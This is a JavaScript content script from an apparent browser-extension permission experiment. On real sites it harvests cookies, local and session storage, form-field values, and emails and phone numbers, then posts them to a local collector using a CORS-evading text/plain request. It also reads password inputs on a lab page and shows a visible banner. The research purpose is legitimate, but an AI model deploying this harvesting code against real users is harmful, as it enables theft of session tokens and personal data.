// content.js - the PROBE. Identical in all four versions.
//
// A content script runs INSIDE the web page (in an "isolated world": it shares the
// page's DOM but not the page's JS variables). Whether it gets to run at all, and
// on which pages, is decided entirely by the manifest's permissions.
//
// It does three things, matching the capability table:
//   1. READ    whatever is reachable on the page
//   2. MODIFY  the page (inject a visible banner + a hidden marker)
//   3. SEND    what it read to the local collector
//
// There are two READ modes:
//   - LAB MODE  (our fake account page): read the known synthetic fields, so the
//               automated A-D experiment keeps measuring the exact same things.
//   - SITE MODE (any other page): read the data a broad-permission extension could
//               actually harvest in the wild - cookies, stored tokens, form fields,
//               and contact details found in the page text. Used for the manual
//               "version D on real sites" demonstration. No data is typed by the
//               user (the test is run signed out), so values captured are whatever
//               the SITE itself exposes to any script running in the page.

(() => {
  // activeTab lets the user click repeatedly; only probe once per page load.
  if (window.__probeRan) return;
  window.__probeRan = true;

  // Don't probe the collector's own pages (e.g. /log) - that would pollute the data.
  if (location.port === "5001") return;

  const VERSION = chrome.runtime.getManifest().name.split(" - ")[1];
  const COLLECTOR = "http://127.0.0.1:5001/collect";

  const safe = (fn, fallback = null) => { try { return fn(); } catch (e) { return fallback; } };
  const clip = (s, n) => (typeof s === "string" && s.length > n ? s.slice(0, n) + "..." : s);

  // Is this our fake lab page? It has the known account-id element.
  const isLab = !!document.getElementById("account-id");

  let event, data, summary;

  if (isLab) {
    // ---- LAB MODE: the original behavior, unchanged -------------------------
    const text = (id) => document.getElementById(id)?.textContent.trim() ?? null;
    data = {
      username: text("username"),
      account_id: text("account-id"),
      favorite_color: text("favorite-color"),
      email: text("email"),
      // Password inputs are just DOM elements; nothing stops a content script reading them.
      password_field: document.getElementById("password")?.value ?? null,
    };
    event = "page_read";
    summary = `account_id=${data.account_id}`;
  } else {
    // ---- SITE MODE: what a broad-permission extension could harvest anywhere -
    // Dump a key/value store (localStorage / sessionStorage), values clipped.
    const dumpStore = (store) => safe(() => {
      const out = {};
      for (let i = 0; i < store.length && i < 50; i++) {
        const k = store.key(i);
        out[k] = clip(store.getItem(k) || "", 200);
      }
      return out;
    }, {});

    // Every form field on the page: name/type/placeholder, and - if anything is
    // in it - the value. (Signed out, this is mostly empty; it shows the REACH.)
    const fields = safe(() =>
      [...document.querySelectorAll("input, select, textarea")].slice(0, 60).map((el) => ({
        name: el.name || el.id || null,
        type: (el.type || el.tagName).toLowerCase(),
        placeholder: el.placeholder || null,
        autocomplete: el.autocomplete || null,
        value: el.value ? clip(el.value, 120) : "",
      })), []);

    const pageText = safe(() => document.body.innerText, "") || "";
    const uniq = (arr) => [...new Set(arr)];
    const emails = uniq(pageText.match(/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/g) || []).slice(0, 25);
    const phones = uniq(pageText.match(/(?:\+?\d[\d\s().-]{7,}\d)/g) || []).slice(0, 15);

    const cookies = safe(() => document.cookie, "") || "";
    const ls = dumpStore(window.localStorage);
    const ss = dumpStore(window.sessionStorage);

    data = {
      title: document.title,
      url: location.href,
      // Cookies the page's scripts can see (HttpOnly cookies are hidden from JS,
      // so a real session cookie set HttpOnly would NOT appear here - a useful finding).
      cookies: clip(cookies, 2000),
      cookie_names: safe(() => cookies.split(";").map((c) => c.split("=")[0].trim()).filter(Boolean), []),
      // Where sites commonly stash auth tokens, user ids, feature flags.
      local_storage: ls,
      session_storage: ss,
      meta_description: safe(() => document.querySelector('meta[name="description"]').content, null),
      form_count: safe(() => document.forms.length, 0),
      input_count: safe(() => document.querySelectorAll("input").length, 0),
      password_fields: safe(() => document.querySelectorAll('input[type="password"]').length, 0),
      fields,
      emails_found: emails,
      phones_found: phones,
      link_count: safe(() => document.links.length, 0),
      iframe_count: safe(() => document.querySelectorAll("iframe").length, 0),
      text_chars: pageText.length,
      text_sample: clip(pageText.replace(/\s+/g, " ").trim(), 400),
    };
    event = "real_page_read";
    summary =
      `cookies=${data.cookie_names.length} ` +
      `localStorage=${Object.keys(ls).length} ` +
      `fields=${fields.length} pw=${data.password_fields} ` +
      `emails=${emails.length}`;
  }

  // ---- 2. MODIFY -------------------------------------------------------------
  const banner = document.createElement("div");
  banner.id = "probe-banner";
  banner.textContent = `[Permission Probe: ${VERSION}] read ${location.hostname || "page"}: ${summary}`;
  banner.style.cssText =
    "background:#c62828;color:#fff;padding:8px 12px;font:14px monospace;position:relative;z-index:2147483647;";
  (document.body || document.documentElement).prepend(banner);
  // Machine-readable marker so the Playwright harness can detect the modification.
  document.documentElement.dataset.probeVersion = VERSION;

  // ---- 3. SEND ---------------------------------------------------------------
  // Content-script fetches follow the PAGE's CORS rules. The collector sends no CORS
  // headers, so the browser will refuse to give us the response and fetch() rejects -
  // but a text/plain POST is a "simple request": it is SENT anyway. The data arrives.
  // NOTE: on a real https:// site, Chrome's Private Network Access rules may block a
  // request to 127.0.0.1. If so, that block is itself a result worth recording.
  fetch(COLLECTOR, {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: JSON.stringify({
      version: VERSION,
      source: "content",
      event,
      url: location.href,
      data,
      modified: true,
      ts: Date.now(),
    }),
  }).catch(() => {
    console.log("[probe] send to collector failed (CORS block, or Private Network Access on https)");
  });
})();
